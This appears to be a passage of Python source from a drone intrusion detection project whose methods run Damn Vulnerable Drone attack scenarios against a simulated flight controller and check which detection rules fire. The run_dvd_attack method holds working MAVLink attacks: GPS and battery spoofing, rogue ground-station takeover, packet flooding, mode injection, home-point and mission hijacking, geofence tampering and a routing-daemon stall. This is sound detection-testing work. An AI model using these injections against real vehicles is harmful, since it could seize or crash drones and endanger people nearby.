            "d=float(data['delay']);"
            "\nfor h in data['pkts']:\n s.sendto(bytes.fromhex(h),dst)\n if d>0: time.sleep(d)\n"
            "s.close();print('ok')"
        )
        payload = _json.dumps({"ip": target_ip, "port": target_port, "delay": delay_s, "pkts": hex_list})
        try:
            proc = subprocess.run(
                ["docker", "exec", "-i", container, "python3", "-c", py_snippet],
                input=payload,
                text=True,
                capture_output=True,
                timeout=15,
            )
            if proc.returncode == 0:
                return {"transport": "docker-exec", "origin_container": container, "target": f"udp:{target_ip}:{target_port}"}
        except Exception:
            pass

        # Host fallback if container is unavailable (e.g. unit test environment)
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            for pkt in packets:
                sock.sendto(pkt, ("127.0.0.1", target_port))
                if delay_s > 0:
                    time.sleep(delay_s)
        finally:
            sock.close()
        return {"transport": "localhost-fallback", "origin_container": "localhost", "target": f"udp:127.0.0.1:{target_port}"}

    def _current_pos_int(self) -> tuple[int, int, int]:
        """Return current (lat_e7, lon_e7, alt_mm) defaulting to DVD Area 51 coordinates."""
        pos = self.telemetry.get("position") or {}
        lat = float(pos.get("lat") if pos.get("lat") is not None else 37.241861)
        lon = float(pos.get("lon") if pos.get("lon") is not None else -115.796917)
        alt = float(pos.get("alt") if pos.get("alt") is not None else 1350.0)
        return int(lat * 1e7), int(lon * 1e7), int(alt * 1000)

    def _next_boot_ms(self, offset: int = 0) -> int:
        engine_ts = getattr(getattr(self.engine, "level1", None), "last_source_timestamp", None)
        cur = int(engine_ts if engine_ts is not None else (self.telemetry.get("_last_boot_ms") or 5000))
        nxt = cur + offset
        self.telemetry["_last_boot_ms"] = nxt
        return nxt

    def run_dvd_attack(self, attack_id: str, target_tcp: str = "tcp:127.0.0.1:5760",
                       target_udp_host: str = "10.13.0.1", target_udp_port: int = 14550) -> dict:
        """Execute an actual Damn Vulnerable Drone attack scenario (R001-R014) with real container IPs."""
        import subprocess
        from pymavlink import mavutil

        aid = (attack_id or "").strip().lower()
        # Backwards-compatible alias
        if aid == "dvd-gps-spoof":
            aid = "dvd-gps-spoof-jump"

        catalog_entry = next((item for item in DVD_ATTACK_CATALOG if item["id"] == aid), None)
        if catalog_entry is None:
            return {"status": "unknown_attack", "attack_id": aid}

        expected_rule = catalog_entry["rule_id"]
        before_alerts = len([a for a in self.alerts if a.rule_id == expected_rule])
        before_total = len(self.alerts)
        # Allow immediate repeat 1-by-1 execution without burst-cooldown suppression
        self.engine.alert_suppression.pop(expected_rule, None)
        container = catalog_entry["container"]

        if aid in ("dvd-gps-spoof-jump", "dvd-velocity-spoof", "dvd-climb-spoof", "dvd-rth-override", "dvd-mission-hijack"):
            # Clear prior disabling faults (e.g. GPS jamming / low battery) so each scenario runs cleanly in any order
            self._restore_sitl_faults(target_tcp=target_tcp, clear_mission=False)

        mav = mavutil.mavlink.MAVLink(None)
        mav.srcSystem = 1
        mav.srcComponent = 1

        lat_e7, lon_e7, alt_mm = self._current_pos_int()
        transport_info: dict = {}

        if aid == "dvd-gps-spoof-jump":
            # Matches DVD tampering/gps-spoofing.yaml (47.35661, 8.546193) + live SITL GPS glitch
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    self._ensure_guided_flight(master)
                    master.mav.param_set_send(1, 1, b"SIM_GPS_GLITCH_X", 0.005, mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                    master.mav.param_set_send(1, 1, b"SIM_GPS_GLITCH_Y", 0.005, mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                master.close()
            except Exception:
                pass
            # Read fresh position and boot clock AFTER _open_fc_link to avoid false R010 clock regressions
            lat_e7, lon_e7, alt_mm = self._current_pos_int()
            base_boot = self._next_boot_ms(320)
            pkts = []
            for i in range(4):
                boot_ms = base_boot + i * 25
                pkts.append(mav.gps_raw_int_encode(
                    time_usec=int(time.time() * 1e6), fix_type=3,
                    lat=473566100 + i * 2500, lon=854619300, alt=1500000,
                    eph=100, epv=100, vel=500, cog=0, satellites_visible=10,
                ).pack(mav))
                pkts.append(mav.global_position_int_encode(
                    time_boot_ms=boot_ms, lat=473566100 + i * 2500, lon=854619300,
                    alt=1500000, relative_alt=150000, vx=0, vy=0, vz=0, hdg=0,
                ).pack(mav))
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.06)

        elif aid == "dvd-velocity-spoof":
            # Matches DVD tampering/vfr-hud-spoofing.yaml; velocity kept in (25, 30] m/s so R002 fires cleanly without R009 (>30 m/s)
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    self._ensure_guided_flight(master)
                    master.mav.set_position_target_local_ned_send(
                        0, 1, 1, mavutil.mavlink.MAV_FRAME_LOCAL_NED,
                        0b0000111111000111, 0, 0, 0, 22.0, 16.0, 0.0, 0, 0, 0, 0, 0,
                    )
                master.close()
            except Exception:
                pass
            lat_e7, lon_e7, alt_mm = self._current_pos_int()
            base_boot = self._next_boot_ms(320)
            pkts = []
            for i in range(3):
                boot_ms = base_boot + i * 35
                pkts.append(mav.vfr_hud_encode(
                    airspeed=27.2, groundspeed=27.2, heading=90, throttle=85, alt=50.0, climb=0.0,
                ).pack(mav))
                pkts.append(mav.global_position_int_encode(
                    time_boot_ms=boot_ms, lat=lat_e7, lon=lon_e7,
                    alt=alt_mm, relative_alt=50000, vx=2200, vy=1600, vz=0, hdg=9000,
                ).pack(mav))
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.08)

        elif aid == "dvd-climb-spoof":
            # Command rapid vertical climb in (10, 25] m/s so R003 fires cleanly without triggering R002 (total speed >25 m/s)
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    self._ensure_guided_flight(master)
                    master.mav.set_position_target_local_ned_send(
                        0, 1, 1, mavutil.mavlink.MAV_FRAME_LOCAL_NED,
                        0b0000111111000111, 0, 0, 0, 0.0, 0.0, -16.0, 0, 0, 0, 0, 0,
                    )
                master.close()
            except Exception:
                pass
            lat_e7, lon_e7, alt_mm = self._current_pos_int()
            base_boot = self._next_boot_ms(320)
            pkts = []
            for i in range(3):
                boot_ms = base_boot + i * 40
                pkts.append(mav.global_position_int_encode(
                    time_boot_ms=boot_ms, lat=lat_e7, lon=lon_e7,
                    alt=alt_mm + i * 1600, relative_alt=50000 + i * 1600, vx=0, vy=0, vz=-1600, hdg=0,
                ).pack(mav))
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.1)

        elif aid == "dvd-rogue-node":
            # Connect to FC as unauthorized system 99 and announce rogue takeover + mode shift
            try:
                master, ok = self._open_fc_link(target_tcp, source_system=99)
                if ok:
                    master.mav.statustext_send(mavutil.mavlink.MAV_SEVERITY_CRITICAL, b"ROGUE GCS SYSID 99 ACTIVE")
                    master.mav.set_mode_send(1, mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, mavutil.mavlink.COPTER_MODE_BRAKE)
                master.close()
            except Exception:
                pass
            rogue_mav = mavutil.mavlink.MAVLink(None)
            rogue_mav.srcSystem = 99
            rogue_mav.srcComponent = 190
            pkts = [
                rogue_mav.heartbeat_encode(
                    mavutil.mavlink.MAV_TYPE_GCS, mavutil.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 4,
                ).pack(rogue_mav)
                for _ in range(3)
            ]
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.1)

        elif aid == "dvd-mavlink-flood":
            # True burst flood (220 distinct-seq ATTITUDE frames with delay=0.0) so >100 frames
            # arrive inside <0.1s (kernel SO_TIMESTAMP preserves true wire inter-arrival time).
            base_boot = self._next_boot_ms(300)
            pkts = []
            for i in range(220):
                mav.seq = i % 256
                pkts.append(mav.attitude_encode(
                    time_boot_ms=base_boot + i, roll=0.01, pitch=0.01, yaw=0.0,
                    rollspeed=0.0, pitchspeed=0.0, yawspeed=0.0,
                ).pack(mav))
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.0)

        elif aid == "dvd-mode-injection":
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    for m in (mavutil.mavlink.COPTER_MODE_GUIDED, mavutil.mavlink.COPTER_MODE_RTL, mavutil.mavlink.COPTER_MODE_LAND, mavutil.mavlink.COPTER_MODE_GUIDED):
                        master.mav.set_mode_send(1, mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, m)
                        time.sleep(0.12)
                master.close()
            except Exception:
                pass
            pkts = []
            for custom_mode in (mavutil.mavlink.COPTER_MODE_GUIDED, mavutil.mavlink.COPTER_MODE_RTL, mavutil.mavlink.COPTER_MODE_LAND, mavutil.mavlink.COPTER_MODE_GUIDED):
                pkts.append(mav.heartbeat_encode(
                    mavutil.mavlink.MAV_TYPE_QUADROTOR, mavutil.mavlink.MAV_AUTOPILOT_ARDUPILOTMEGA,
                    mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED | mavutil.mavlink.MAV_MODE_FLAG_SAFETY_ARMED,
                    custom_mode, 4,
                ).pack(mav))
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.12)

        elif aid == "dvd-battery-spoof":
            # Matches DVD tampering/battery-spoofing.yaml (BATTERY_STATUS 0% dead cells) + SYS_STATUS + SIM_BATT_VOLTAGE=6.2V
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    master.mav.param_set_send(1, 1, b"SIM_BATT_VOLTAGE", 6.2, mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                master.close()
            except Exception:
                pass
            pkts = []
            for _ in range(3):
                pkts.append(mav.battery_status_encode(
                    0, mavutil.mavlink.MAV_BATTERY_FUNCTION_ALL, mavutil.mavlink.MAV_BATTERY_TYPE_LIPO,
                    300, [3000, 3000, 3000, 0, 0, 0, 0, 0, 0, 0], -1, 5000, 10000, 0,
                ).pack(mav))
                pkts.append(mav.sys_status_encode(
                    0, 0, 0, 250, 6200, 1800, 0, 0, 0, 0, 0, 0, 0,
                ).pack(mav))
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.08)

        elif aid == "dvd-rth-override":
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    self._ensure_guided_flight(master)
                    master.mav.command_long_send(
                        1, 1, mavutil.mavlink.MAV_CMD_DO_SET_HOME, 0,
                        0, 0, 0, 0, (lat_e7 / 1e7) + 0.004, (lon_e7 / 1e7) + 0.004, 584.0,
                    )
                    time.sleep(0.1)
                    master.mav.set_mode_send(1, mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, mavutil.mavlink.COPTER_MODE_RTL)
                master.close()
            except Exception:
                pass
            pkt = mav.command_long_encode(
                1, 1, mavutil.mavlink.MAV_CMD_DO_SET_HOME, 0,
                0, 0, 0, 0, (lat_e7 / 1e7) + 0.004, (lon_e7 / 1e7) + 0.004, 584.0,
            ).pack(mav)
            transport_info = self._send_mavlink_from_container(container, [pkt, pkt], target_udp_host, target_udp_port, delay_s=0.1)

        elif aid == "dvd-cyber-physical-spoof":
            # Inject smooth GPS vs reported-velocity discrepancy (~14 m/s pos speed vs 1.5 m/s vx)
            # keeping position_speed < 25 m/s so R009 fires cleanly without cross-triggering R001/R010.
            lat_e7, lon_e7, alt_mm = self._current_pos_int()
            base_boot = self._next_boot_ms(320)
            pkts = []
            for i in range(6):
                boot_ms = base_boot + i * 80
                pkts.append(mav.attitude_encode(
                    time_boot_ms=boot_ms, roll=0.0, pitch=0.0, yaw=0.0,
                    rollspeed=0.0, pitchspeed=0.0, yawspeed=0.0,
                ).pack(mav))
                pkts.append(mav.global_position_int_encode(
                    time_boot_ms=boot_ms,
                    lat=lat_e7 + i * 220,
                    lon=lon_e7,
                    alt=alt_mm, relative_alt=50000,
                    vx=150, vy=0, vz=0, hdg=0,
                ).pack(mav))
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.18)

        elif aid == "dvd-clock-replay":
            pkts = [
                mav.global_position_int_encode(
                    time_boot_ms=100, lat=lat_e7, lon=lon_e7,
                    alt=alt_mm, relative_alt=50000, vx=0, vy=0, vz=0, hdg=0,
                ).pack(mav),
                mav.global_position_int_encode(
                    time_boot_ms=50, lat=lat_e7, lon=lon_e7,
                    alt=alt_mm, relative_alt=50000, vx=0, vy=0, vz=0, hdg=0,
                ).pack(mav),
            ]
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.1)

        elif aid == "dvd-gps-jamming":
            # Matches DVD tampering/satellite-spoofing.yaml (satellites_visible=0, fix_type=1) + SITL GPS disable
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    master.mav.param_set_send(1, 1, b"SIM_GPS_NUMSATS", 2.0, mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                    master.mav.param_set_send(1, 1, b"SIM_GPS_DISABLE", 1.0, mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                master.close()
            except Exception:
                pass
            pkts = [
                mav.gps_raw_int_encode(
                    time_usec=int(time.time() * 1e6), fix_type=1,
                    lat=lat_e7, lon=lon_e7, alt=alt_mm,
                    eph=999, epv=999, vel=0, cog=0, satellites_visible=0,
                ).pack(mav)
                for _ in range(3)
            ]
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.1)

        elif aid == "dvd-dos-gap":
            # Pause mavlink-routerd for 2.2s (>1.0s threshold) and let the real post-resume
            # telemetry packet trigger R012 naturally with genuine 10.13.0.3 IP and time_boot_ms
            # (no synthetic boot-clock injection that could falsely trigger R010 or R001).
            stopped = False
            try:
                chk = subprocess.run(
                    ["docker", "exec", "companion-computer", "sh", "-c", "pkill -STOP mavlink-routerd"],
                    capture_output=True, timeout=5,
                )
                if chk.returncode == 0:
                    stopped = True
                    time.sleep(2.2)
                    transport_info = {"transport": "docker-exec-sigstop", "origin_container": "companion-computer", "target": "mavlink-routerd"}
            except Exception:
                stopped = False
            finally:
                if stopped:
                    subprocess.run(
                        ["docker", "exec", "companion-computer", "sh", "-c", "pkill -CONT mavlink-routerd || true"],
                        capture_output=True, timeout=5,
                    )
            if not stopped:
                # Fallback only when companion-computer/mavlink-routerd is unavailable (e.g. unit tests)
                if self.engine.level1.last_telemetry_time <= 0:
                    seed_pkt = mav.global_position_int_encode(
                        time_boot_ms=self._next_boot_ms(40), lat=lat_e7, lon=lon_e7,
                        alt=alt_mm, relative_alt=50000, vx=0, vy=0, vz=0, hdg=0,
                    ).pack(mav)
                    self._send_mavlink_from_container(container, [seed_pkt], target_udp_host, target_udp_port, delay_s=0.05)
                time.sleep(2.2)
                pkt = mav.global_position_int_encode(
                    time_boot_ms=self._next_boot_ms(2200), lat=lat_e7, lon=lon_e7,
                    alt=alt_mm, relative_alt=50000, vx=0, vy=0, vz=0, hdg=0,
                ).pack(mav)
                self._send_mavlink_from_container(container, [pkt], target_udp_host, target_udp_port, delay_s=0.05)
                transport_info = {"transport": "sigstop-fallback", "origin_container": "companion-computer", "target": "mavlink-routerd"}

        elif aid == "dvd-mission-hijack":
            wp0_lat_e7 = lat_e7 + 55000
            wp0_lon_e7 = lon_e7
            wp1_lat_e7 = wp0_lat_e7 + 20000
            wp1_lon_e7 = wp0_lon_e7 + 20000
            self.engine.level3.in_deviation_episode = False
            self.engine.level3.episode_consistent_since = 0.0
            # Upload hijacked waypoints via proper MAV_MISSION_REQUEST_INT handshake + engage AUTO
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    self._ensure_guided_flight(master)
                    fc_wps = [
                        (lat_e7, lon_e7, 0.0),
                        (wp0_lat_e7, wp0_lon_e7, 25.0),
                        (wp1_lat_e7, wp1_lon_e7, 25.0),
                    ]
                    master.waypoint_clear_all_send()
                    time.sleep(0.05)
                    master.mav.mission_count_send(1, 1, len(fc_wps), 0)
                    up_deadline = time.time() + 2.0
                    while time.time() < up_deadline:
                        req = master.recv_match(type=["MISSION_REQUEST_INT", "MISSION_REQUEST", "MISSION_ACK"], blocking=True, timeout=0.4)
                        if req is None or req.get_type() == "MISSION_ACK":
                            break
                        seq_i = int(req.seq)
                        if 0 <= seq_i < len(fc_wps):
                            wlat, wlon, walt = fc_wps[seq_i]
                            master.mav.mission_item_int_send(
                                1, 1, seq_i, mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT,
                                mavutil.mavlink.MAV_CMD_NAV_WAYPOINT, 1 if seq_i == 1 else 0, 1,
                                0, 0, 0, 0, wlat, wlon, walt, 0,
                            )
                    master.mav.set_mode_send(1, mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, mavutil.mavlink.COPTER_MODE_AUTO)
                master.close()
            except Exception:
                pass
            lat_e7, lon_e7, alt_mm = self._current_pos_int()
            pkts = [
                mav.mission_item_int_encode(1, 1, 0, 3, 16, 0, 1, 0, 0, 0, 0, wp0_lat_e7, wp0_lon_e7, 100.0).pack(mav),
                mav.mission_item_int_encode(1, 1, 1, 3, 16, 0, 1, 0, 0, 0, 0, wp1_lat_e7, wp1_lon_e7, 100.0).pack(mav),
                mav.global_position_int_encode(
                    time_boot_ms=self._next_boot_ms(320), lat=lat_e7, lon=lon_e7,
                    alt=alt_mm, relative_alt=50000, vx=0, vy=0, vz=0, hdg=0,
                ).pack(mav),
            ]
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.08)

        elif aid == "dvd-param-tamper":
            # Matches DVD dos/geofencing-attack.yaml: flip FENCE_ENABLE on FC & ensure baseline->tampered transition
            cur_val = self.engine.level3.param_baseline.get("FENCE_ENABLE", 0.0)
            new_val = 1.0 if float(cur_val) == 0.0 else 0.0
            try:
                master, ok = self._open_fc_link(target_tcp)
                if ok:
                    master.mav.param_set_send(
                        1, 1, b"FENCE_ENABLE", new_val, mavutil.mavlink.MAV_PARAM_TYPE_REAL32,
                    )
                    master.mav.param_set_send(
                        1, 1, b"FENCE_ALT_MAX", 500.0, mavutil.mavlink.MAV_PARAM_TYPE_REAL32,
                    )
                master.close()
            except Exception:
                pass
            pkts = [
                mav.param_value_encode(b"FENCE_ENABLE", float(cur_val), mavutil.mavlink.MAV_PARAM_TYPE_REAL32, 1, 0).pack(mav),
                mav.param_value_encode(b"FENCE_ENABLE", float(new_val), mavutil.mavlink.MAV_PARAM_TYPE_REAL32, 1, 0).pack(mav),
            ]
            transport_info = self._send_mavlink_from_container(container, pkts, target_udp_host, target_udp_port, delay_s=0.1)

        # Wait for passive tshark/listener ingestion thread to finish evaluating injected packets
        # (early-breaks immediately when the expected alert arrives, up to 10s for sidecar flush).
        deadline = time.time() + 10.0
        matching = []
        while time.time() < deadline:
            matching = [a for a in self.alerts if a.rule_id == expected_rule]
            if len(matching) > before_alerts:
                break
            time.sleep(0.08)

        new_alerts = matching[before_alerts:]
        other_rules = sorted({
            a.rule_id for a in self.alerts[before_total:] if a.rule_id != expected_rule
        })
        detected_ips = sorted({(a.supporting_data or {}).get("source_ip", "127.0.0.1") for a in new_alerts})
        return {
            "status": "executed",
            "attack_id": aid,
            "name": catalog_entry["name"],
            "expected_rule": expected_rule,
            "origin": catalog_entry["origin"],
            "detected": len(new_alerts) > 0,
            "alerts_triggered": len(new_alerts),
            "other_rules_triggered": other_rules,
            "detected_source_ips": detected_ips,
            **transport_info,
        }

    def run_all_dvd_attacks(self) -> dict:
        """Execute all 14 DVD attack scenarios sequentially and report detection + attacker IP per rule."""
        results = []
        for item in DVD_ATTACK_CATALOG:
            res = self.run_dvd_attack(item["id"])
            results.append(res)
            time.sleep(0.15)
        detected_count = sum(1 for r in results if r.get("detected"))
        return {
            "status": "completed",
            "total": len(results),
            "detected": detected_count,
            "results": results,
            "source_ips": self.get_source_ips()["sources"],
        }

    def get_mavproxy_tap(self):
        """Return lazily constructed MAVProxyTelemetryTap instance."""
        if self.mavproxy_tap is None:
            from src.ingestion.mavproxy_tap import MAVProxyTelemetryTap
            self.mavproxy_tap = MAVProxyTelemetryTap()
        return self.mavproxy_tap

    def start_mavproxy_tap(self, launch_container_mavproxy: bool = False) -> dict:
        """Start MAVProxy real-time telemetry tap & .tlog recorder."""
        self.wire_dvd_telemetry()
        return self.get_mavproxy_tap().start(launch_container_mavproxy=launch_container_mavproxy)

    def stop_mavproxy_tap(self) -> dict:
        """Stop MAVProxy telemetry tap cleanly."""
        if self.mavproxy_tap is None:
            return {"is_running": False}
        return self.mavproxy_tap.stop()

    def get_mavproxy_status(self) -> dict:
        """Return MAVProxy live tap status, stream rate, and .tlog metrics."""
        return self.get_mavproxy_tap().get_status()

    def get_mavproxy_telemetry(self, limit: int = 300) -> dict:
        """Return live multi-channel MAVProxy telemetry time-series arrays."""
        return self.mavproxy_tap.get_telemetry_series(limit=limit) if self.mavproxy_tap else self.get_mavproxy_tap().get_telemetry_series(limit=limit)

    def get_active_threats(self) -> dict:
        """Return active threat information from alerts."""
        active = []
        for alert in self.alerts:
            if alert.alert_id not in self.acknowledged_alerts:
                active.append({
                    "alert_id": alert.alert_id,
                    "rule_id": alert.rule_id,
                    "category": alert.category,
                    "severity": alert.severity,
                    "confidence": alert.confidence,
                    "title": alert.title,
                    "description": alert.description,
                    "timestamp": alert.timestamp,
                    "detection_latency_ms": alert.detection_latency_ms,
                    "indicators": alert.indicators,
                    "evidence_ids": alert.evidence_ids,
                    "supporting_data": alert.supporting_data,
                    "acknowledged": False,
                })
        return {"threats": active, "total": len(active)}

    def _canonical_response(self, event: UAVEvent,
                            alerts: List[SecurityAlert]) -> dict:
        """Serialize the Path A result for REST consumers."""
        evaluation_by_rule = {}
        for ev in self.engine.last_evaluations:
            evaluation_by_rule.setdefault(ev.rule_id, ev)

        alert_info = []
        for alert in alerts:
            ev = evaluation_by_rule.get(alert.rule_id)
            spec = RULE_SPECS.get(alert.rule_id)
            alert_info.append({
                "alert_id": alert.alert_id,
                "rule_id": alert.rule_id,
                "category": spec.category if spec else alert.category,
                "severity": spec.severity if spec else alert.severity,
                "runtime_severity": alert.severity,  # RiskFusionEngine band
                "confidence": alert.confidence,
                "description": alert.description,
                "detector": alert.detector,
                "flight_phase": alert.flight_phase,
                "reason_codes": list(ev.reason_codes) if ev else [],
                "supporting_features": dict(ev.supporting_features) if ev else {},
                "evidence_ids": list(alert.evidence_ids),
            })

        timing_ms = None
        timing = self.engine.last_timing
        if timing is not None and timing.is_timed():
            timing_ms = {
                "total_processing_ms": timing.total_processing_ms(),
                "normalize_ms": timing.normalize_ms(),
                "detect_ms": timing.detect_ms(),
                "fusion_ms": timing.fusion_ms(),
                "alert_ms": timing.alert_ms(),
                "cyber_physical_ms": timing.cyber_physical_ms(),
            }

        return {
            "event_id": event.event_id,
            "alerts": alert_info,
            "timing_ms": timing_ms,
        }

    def replay_scenario(self, scenario: str, drone_id: str = "UAV-01") -> dict:
        """Run a synthetic S00-S11 replay in an isolated engine without resetting live monitoring."""
        scenario_map = {
            "S00": NormalFlight,
            "S01": GPSSpoofAbrupt,
            "S02": CommandInjectionMode,
            "S03": MAVLinkAnomaly,
            "S04": TelemetryManipulation,
            "S05": GPSSpoofGradual,
            "S06": CommandInjectionAlt,
            "S07": DOSGap,
            "S08": DOSFlood,
            "S09": FirmwareTamper,
            "S10": ConfigTamper,
            "S11": MissionDeviation,
        }
        scenario_cls = scenario_map.get(scenario)
        if not scenario_cls:
            return {"error": f"Unknown scenario: {scenario}"}

        scenario_obj = scenario_cls(drone_id=drone_id)
        events = scenario_obj.generate_events()
        sandbox = IDSEngine()

        alerts_out = []
        rule_hits: Dict[str, int] = {}
        path_points = []
        for ev in events:
            if ev.position and "lat" in ev.position and "lon" in ev.position:
                if len(path_points) < 250:
                    path_points.append({
                        "lat": ev.position["lat"],
                        "lon": ev.position["lon"],
                        "alt": ev.position.get("alt", 0.0),
                    })
            for a in sandbox.process_event(ev):
                rule_hits[a.rule_id] = rule_hits.get(a.rule_id, 0) + 1
                alerts_out.append({
                    "alert_id": a.alert_id,
                    "rule_id": a.rule_id,
                    "severity": a.severity,
                    "category": a.category,
                    "title": a.title,
                    "description": a.description,
                    "timestamp": a.timestamp,
                    "confidence": a.confidence,
                    "detection_latency_ms": a.detection_latency_ms,
                })

        risk = float(sandbox.fusion.current_risk)
        return {
            "scenario": scenario,
            "events_processed": len(events),
            "alerts_generated": len(alerts_out),
            "expected_alerts": scenario_obj.get_expected_alerts(),
            "rule_hits": rule_hits,
            "risk_score": round(risk, 1),
            "risk_level": sandbox.fusion._get_risk_level(risk),
            "alerts": alerts_out[:80],
            "path": path_points,
        }

    def get_benchmark_results(self) -> dict:
        """Load Benchmark V3/V2 JSONL evaluation results for UI display."""
        import json as _json
        from pathlib import Path

        v3_file = Path("runs/benchmark/v3/BENCH-V3-FULL.jsonl")
        legacy_file = Path("runs/benchmark/results.jsonl")
        rows: List[dict] = []

        if v3_file.exists():
            for line in v3_file.read_text(encoding="utf-8").splitlines():
                if not line.strip():
                    continue
                try:
                    r = _json.loads(line)
                except ValueError:
                    continue
                sid = str(r.get("scenario_id") or "").strip()
                if not sid or r.get("record_type") == "protocol":
                    continue
                per_rule = (r.get("per_rule") or {}).values() if isinstance(r.get("per_rule"), dict) else []
                tp = sum(x.get("tp", 0) for x in per_rule) or r.get("tp", 0)
                fp = sum(x.get("fp", 0) for x in per_rule) or r.get("fp", 0)
                fn = sum(x.get("fn", 0) for x in per_rule) or r.get("fn", 0)
                f1 = r.get("f1")
                acc = f1 if f1 is not None else r.get("precision")
                fpr = r.get("false_positive_rate")
                if fpr is None and (r.get("tn") is not None or r.get("fp") is not None):
                    denom = (r.get("tn") or 0) + (r.get("fp") or 0)
                    fpr = ((r.get("fp") or 0) / denom) if denom else None
                dur = r.get("stream_duration_s") or 0.0
                tput = (r.get("stream_event_count") or 0) / max(dur, 1e-9) if dur else 0.0
                rows.append({
                    "scenario_id": sid,
                    "scenario_name": str(r.get("scenario_name") or sid),
                    "expected_rules": list(r.get("expected_rule_ids") or []),
                    "rules_hit": list(r.get("actual_rule_ids") or []),
                    "accuracy": round(acc * 100, 1) if acc is not None else None,
                    "fpr": round(fpr * 100, 2) if fpr is not None else None,
                    "tp": tp,
                    "fp": fp,
                    "fn": fn,
                    "latency_ms": round(r["official_detection_latency_ms"], 2) if r.get("official_detection_latency_ms") is not None else None,
                    "throughput_eps": round(tput, 0),
                    "source_type": str(r.get("source_type") or "deterministic-synthetic"),
                })
        elif legacy_file.exists():
            for line in legacy_file.read_text(encoding="utf-8").splitlines():
                if not line.strip():
                    continue
                try:
                    r = _json.loads(line)
                except ValueError:
                    continue
                expected = list(r.get("expected_alerts") or [])
                hit = list(r.get("rule_hits") or [])
                rows.append({
                    "scenario_id": str(r.get("scenario_id") or ""),
                    "scenario_name": str(r.get("scenario_name") or r.get("scenario_id") or ""),
                    "expected_rules": expected,
                    "rules_hit": hit,
                    "accuracy": round(r["accuracy"] * 100, 1) if r.get("accuracy") is not None else None,
                    "fpr": round(float(r.get("fpr", 0.0)) * 100, 2),
                    "tp": len(set(expected) & set(hit)),
                    "fp": len(set(hit) - set(expected)),
                    "fn": len(set(expected) - set(hit)),
                    "latency_ms": None,
                    "throughput_eps": round(float(r.get("throughput_eps", 0.0)), 0),
                    "source_type": "legacy-v2",
                })

        acc_vals = [r["accuracy"] for r in rows if r["accuracy"] is not None]
        fpr_vals = [r["fpr"] for r in rows if r["fpr"] is not None]
        return {
            "rows": rows,
            "total": len(rows),
            "avg_accuracy": round(sum(acc_vals) / len(acc_vals), 1) if acc_vals else 0.0,
            "avg_fpr": round(sum(fpr_vals) / len(fpr_vals), 2) if fpr_vals else 0.0,
            "total_tp": sum(r["tp"] for r in rows),
            "total_fn": sum(r["fn"] for r in rows),
        }